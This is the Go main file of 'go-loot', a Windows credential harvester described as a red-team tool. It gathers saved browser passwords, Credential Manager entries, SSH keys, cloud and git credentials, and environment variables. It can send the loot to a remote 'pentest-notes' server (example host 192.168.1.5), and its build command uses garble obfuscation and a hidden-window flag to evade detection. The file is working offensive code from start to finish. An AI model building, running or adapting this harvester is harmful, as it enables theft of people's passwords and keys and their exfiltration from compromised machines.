//go:build windows

// go-loot — Windows credential harvester for authorized red team use.
//
// Build (cross-compile from Linux):
//
//	GOOS=windows GOARCH=amd64 CGO_ENABLED=0 \
//	  garble -seed=random -literals build -ldflags="-s -w -H windowsgui" \
//	  -o go-loot.exe ./cmd/go-loot/
package main

import (
	"encoding/json"
	"flag"
	"fmt"
	"os"

	"go-loot/internal/loot"
)

const usage = `go-loot — Windows credential harvester

Usage:
  go-loot.exe [flags]

Sources (all enabled by default):
  -no-browser   Skip browser credential harvesting (Chrome, Edge, Brave, Firefox)
  -no-credman   Skip Windows Credential Manager
  -no-files     Skip credential file scanning (SSH keys, .aws, git, etc.)
  -no-env       Skip environment variable scanning

Output:
  -out    <path>    Write output to file instead of stdout
  -json             Output as JSON
  -pipe   <url>     Pipe results to pentest-notes (e.g. http://127.0.0.1:8080)
  -token  <token>   JWT token for pentest-notes authentication (required with -pipe)
  -target <host>    Target identifier for pentest-notes (required with -pipe)

Examples:
  go-loot.exe
  go-loot.exe -out C:\Windows\Temp\loot.txt
  go-loot.exe -no-browser -no-files -no-env
  go-loot.exe -pipe http://192.168.1.5:8080 -token eyJ... -target WORKSTATION01
`

func main() {
	fs := flag.NewFlagSet("go-loot", flag.ExitOnError)

	noBrowser  := fs.Bool("no-browser", false, "Skip browser harvesting")
	noCredMan  := fs.Bool("no-credman", false, "Skip Credential Manager")
	noFiles    := fs.Bool("no-files",   false, "Skip file scanning")
	noEnv      := fs.Bool("no-env",     false, "Skip env var scanning")
	outFile    := fs.String("out",      "",    "Output file path")
	jsonOut    := fs.Bool("json",       false, "JSON output")
	pipeURL    := fs.String("pipe",     "",    "pentest-notes base URL")
	pipeToken  := fs.String("token",    "",    "JWT token for pentest-notes")
	pipeTarget := fs.String("target",   "",    "Target identifier for pentest-notes")
	helpFlag   := fs.Bool("h",          false, "Show help")

	fs.Usage = func() { fmt.Fprint(os.Stderr, usage) }
	fs.Parse(os.Args[1:])

	if *helpFlag {
		fmt.Print(usage)
		return
	}

	var allCreds []loot.Credential

	if !*noBrowser {
		fmt.Fprintln(os.Stderr, "[*] Harvesting browser credentials...")
		if creds, err := loot.LootChromium(); err != nil {
			fmt.Fprintf(os.Stderr, "[-] Chromium: %v\n", err)
		} else {
			allCreds = append(allCreds, creds...)
		}
		if creds, err := loot.LootFirefox(); err != nil {
			fmt.Fprintf(os.Stderr, "[-] Firefox: %v\n", err)
		} else {
			allCreds = append(allCreds, creds...)
		}
	}

	if !*noCredMan {
		fmt.Fprintln(os.Stderr, "[*] Harvesting Credential Manager...")
		if creds, err := loot.LootCredMan(); err != nil {
			fmt.Fprintf(os.Stderr, "[-] CredMan: %v\n", err)
		} else {
			allCreds = append(allCreds, creds...)
		}
	}

	if !*noFiles {
		fmt.Fprintln(os.Stderr, "[*] Scanning credential files...")
		if creds, err := loot.LootFiles(); err != nil {
			fmt.Fprintf(os.Stderr, "[-] Files: %v\n", err)
		} else {
			allCreds = append(allCreds, creds...)
		}
	}

	if !*noEnv {
		fmt.Fprintln(os.Stderr, "[*] Scanning environment variables...")
		allCreds = append(allCreds, loot.LootEnvVars()...)
	}

	out := os.Stdout
	if *outFile != "" {
		f, err := os.Create(*outFile)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[-] Cannot create output file: %v\n", err)
			os.Exit(1)
		}
		defer f.Close()
		out = f
	}

	if *jsonOut {
		enc := json.NewEncoder(out)
		enc.SetIndent("", "  ")
		enc.Encode(allCreds)
	} else {
		loot.PrintCredentials(allCreds, out)
	}

	if *pipeURL != "" {
		if *pipeToken == "" || *pipeTarget == "" {
			fmt.Fprintln(os.Stderr, "[-] -token and -target are required with -pipe")
			os.Exit(1)
		}
		if err := loot.PipeToNotes(allCreds, *pipeURL, *pipeToken, *pipeTarget); err != nil {
			fmt.Fprintf(os.Stderr, "[-] Pipe error: %v\n", err)
		}
	}
}
